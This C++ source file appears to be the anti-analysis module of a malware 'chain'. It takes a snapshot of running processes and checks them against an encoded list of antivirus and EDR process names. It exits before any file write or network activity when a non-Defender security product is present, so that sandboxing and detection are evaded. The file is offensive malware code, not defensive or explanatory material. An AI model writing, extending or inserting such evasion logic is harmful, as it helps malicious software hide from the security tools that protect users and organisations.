#include "rbh_shared.h"
#include <tlhelp32.h>

// av_check.cpp - security-product gate.
// A non-Defender AV/EDR engine means the chain is being watched, sandboxed
// or detonated. Quit before any write or network traffic instead of running
// into it. Defender itself is expected and does not trip the gate.

namespace {

bool NameInList(const WCHAR* exe, const WCHAR* list) {
    if (!exe || !list) return false;
    for (const WCHAR* item = list; *item; item += wcslen(item) + 1) {
        if (_wcsicmp(exe, item) == 0) return true;
    }
    return false;
}

}  // namespace

bool AvPresent() {
    WCHAR list[512] = {0};
    StreamDecodeWide(kAvProcessNames, sizeof(kAvProcessNames), list, 512);
    if (!list[0]) return false;

    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W entry{};
    entry.dwSize = sizeof(entry);
    bool found = false;
    for (BOOL ok = Process32FirstW(snapshot, &entry); ok; ok = Process32NextW(snapshot, &entry)) {
        if (NameInList(entry.szExeFile, list)) {
            found = true;
            break;
        }
    }
    CloseHandle(snapshot);
    return found;
}
